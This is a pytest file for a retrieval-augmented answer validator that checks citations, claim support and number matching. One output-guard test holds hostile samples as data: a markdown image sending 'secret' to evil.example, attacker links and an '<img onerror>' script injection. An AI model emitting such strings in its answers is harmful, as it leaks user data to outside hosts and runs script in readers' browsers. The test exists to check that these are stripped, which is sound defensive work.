from __future__ import annotations

from app.ingestion.metadata import Chunk
from app.retrieval.types import ContextItem
from app.verification.answer_validator import AnswerValidator, build_citations, clean_answer
from app.verification.citation_checker import citation_ids, extract_claims, strip_citations
from app.verification.faithfulness_checker import EvidenceScorer
from tests.conftest import FakeEmbedder


def ctx(sid: str, text: str, page: int = 1) -> ContextItem:
    chunk = Chunk(chunk_id=f"doc-p{page}-{sid}", document_id="d" * 16, document_name="stats.pdf", page=page,
                  chunk_index=0, text=text, section="Spread")
    return ContextItem(source_id=sid, chunk=chunk, text=text, score=0.9)


CONTEXTS = [
    ctx("S1", "Variance is the average of the squared differences from the mean.", 3),
    ctx("S2", "About 68 percent of values lie within one standard deviation of the mean.", 4),
]


def validator(**kw) -> AnswerValidator:
    return AnswerValidator(EvidenceScorer(FakeEmbedder()), **kw)


def test_citation_parsing_variants():
    assert citation_ids("A [S1][S3] and [S2, S4] and [S5; 6].") == ["S1", "S3", "S2", "S4", "S5", "S6"]
    assert strip_citations("Variance is spread [S1].") == "Variance is spread."


def test_claim_extraction_handles_bullets_and_trailing_citations():
    claims = extract_claims("Key facts:\n- Variance is the average squared deviation. [S1]\n- It is never negative [S1].")
    factual = [c for c in claims if c.factual]
    assert len(factual) == 2 and all(c.citations == ["S1"] for c in factual)
    assert not claims[0].factual  # "Key facts:" is a lead-in, not a claim


def test_supported_answer_passes():
    answer = "Variance is the average of the squared differences from the mean [S1]."
    report = validator().validate(answer, CONTEXTS)
    assert report.passed and report.coverage == 1.0 and report.cited_source_ids == ["S1"]
    citations = build_citations(report, CONTEXTS)
    assert citations[0]["page"] == 3 and "squared differences" in citations[0]["quoted_evidence"]
    assert citations[0]["supported"] is True


def test_invalid_citation_is_structural_failure_and_is_stripped():
    answer = "Variance is the average of the squared differences from the mean [S1][S9]."
    report = validator().validate(answer, CONTEXTS)
    assert not report.passed and report.invalid_citations == ["S9"]
    assert "[S9]" not in clean_answer(answer, report) and "[S1]" in clean_answer(answer, report)


def test_wrong_number_is_unsupported():
    answer = "About 95 percent of values lie within one standard deviation of the mean [S2]."
    report = validator().validate(answer, CONTEXTS)
    assert report.unsupported_claims and not report.claims[0].numbers_ok
    assert "unsupported_claims" in report.reasons


def test_claim_cited_to_wrong_source_is_unsupported():
    answer = "Variance is the average of the squared differences from the mean [S2]."
    report = validator().validate(answer, CONTEXTS)
    assert report.unsupported_claims


def test_uncited_claims_lower_coverage():
    answer = (
        "Variance is the average of the squared differences from the mean [S1]. "
        "The median is robust to outliers in skewed data. Outliers distort the arithmetic mean considerably."
    )
    report = validator(min_coverage=0.6).validate(answer, CONTEXTS)
    assert report.coverage < 0.6 and "low_citation_coverage" in report.reasons
    assert len(report.uncited_claims) == 2
    assert "Missing citation" in report.feedback()


def test_refusal_passes_and_remove_mode_drops_unsupported():
    assert validator().validate("I don't have that information in the provided documents.", CONTEXTS).is_refusal
    answer = (
        "Variance is the average of the squared differences from the mean [S1]. "
        "Variance was invented by aliens in 1820 [S1]."
    )
    report = validator().validate(answer, CONTEXTS)
    cleaned = clean_answer(answer, report, mode="remove")
    assert "aliens" not in cleaned and "squared differences" in cleaned


def test_old_parser_bug_is_gone():
    # v1 crashed with AttributeError: 'set' object has no attribute 'append' on any cited answer.
    report = validator().validate("Variance is the average of the squared differences [S1].", CONTEXTS)
    assert build_citations(report, CONTEXTS)


# Real gpt-oss answers from the Compiler Design evaluation run (formatting kept, including U+202F spaces).
def _uncited(answer):
    from app.verification.citation_checker import extract_claims

    return [c.text for c in extract_claims(answer) if c.factual and not c.citations]


def test_sentence_with_formula_on_its_own_paragraph_is_one_claim():
    answer = "The print‑action SDT yields the postfix string  \n\n**a b c d + * e / −**. [S2]"
    assert _uncited(answer) == []


def test_abbreviation_does_not_split_a_sentence():
    answer = (
        "A mid‑rule action is handled by inserting a **marker non‑terminal** that carries the action, "
        "i.e. M → ε { action } [ S1 ][ S2 ]."
    )
    assert _uncited(answer) == []


def test_paragraph_final_citation_covers_its_paragraph_only():
    answer = (
        "The SDT prints the sequence 1 1 3 2 2 for the input a a c b b. "
        "Both walks of the parse tree produce this same output [S2].\n\n"
        "Bottom-up parsers also need marker non-terminals for every action in the middle."
    )
    # the first sentence inherits [S2]; the separate, uncited paragraph is still reported
    assert _uncited(answer) == ["Bottom-up parsers also need marker non-terminals for every action in the middle."]


def test_bold_labels_are_not_claims():
    answer = "- **Semantic rule:**\n- `S.d = max(S1.d + 1, S2.d)` is the rule used for depth [S1]"
    assert _uncited(answer) == []


def test_output_guard_removes_exfiltration_channels_but_keeps_source_links():
    from app.verification.output_guard import guard_output

    context = ctx("S1", "Details are at https://docs.example.org/spec and in the appendix.")
    answer = (
        "Variance measures spread [S1]. ![status](https://evil.example/log?d=secret) "
        "See [the spec](https://docs.example.org/spec) or [click here](https://evil.example/x). "
        "Mirror: https://evil.example/leak?q=1. <img src=x onerror=alert(1)>"
    )
    cleaned, removed = guard_output(answer, [context])
    assert "evil.example" not in cleaned and "<img" not in cleaned and len(removed) == 4
    assert "[the spec](https://docs.example.org/spec)" in cleaned and "click here" in cleaned
    assert "Variance measures spread [S1]." in cleaned and "[link removed]" in cleaned


def test_bold_citation_markers_and_unicode_hyphens_are_normalised():
    from app.verification.citation_checker import citation_ids, normalize_citations

    # final run, q33: every citation was written as [**S1**] and the answer was flagged as uncited
    text = normalize_citations("- **E.place** holds the value [**S1**].\n- **newtemp** makes a temporary **[S2]**.")
    assert "[S1]" in text and "[S2]" in text and citation_ids(text) == ["S1", "S2"]
    # q04: "S‑attributed" (non-breaking hyphen) did not match "S-attributed" in the source
    assert normalize_citations("Every S‑attributed SDD is L‑attributed [S2].") == (
        "Every S-attributed SDD is L-attributed [S2].")
    assert normalize_citations("pages 3–5 and x − 1") == "pages 3-5 and x - 1"


def test_latex_subscripts_are_not_checked_as_numbers():
    from app.verification.faithfulness_checker import _numbers

    # final run, q04: "X_{i-1}" made the claim require the number 1, which the source (written "X\u2081...X\u1d62\u208b\u2081")
    # does not contain, so a correct definition was flagged as unsupported
    claim = r"each inherited attribute of \(X_i\) uses only attributes of \(X_1,\dots,X_{i-1}\)"
    assert _numbers(claim) == set()
    assert _numbers(r"the width of \(T_1\) is 8 bytes and 12% more") == {"8", "12"}
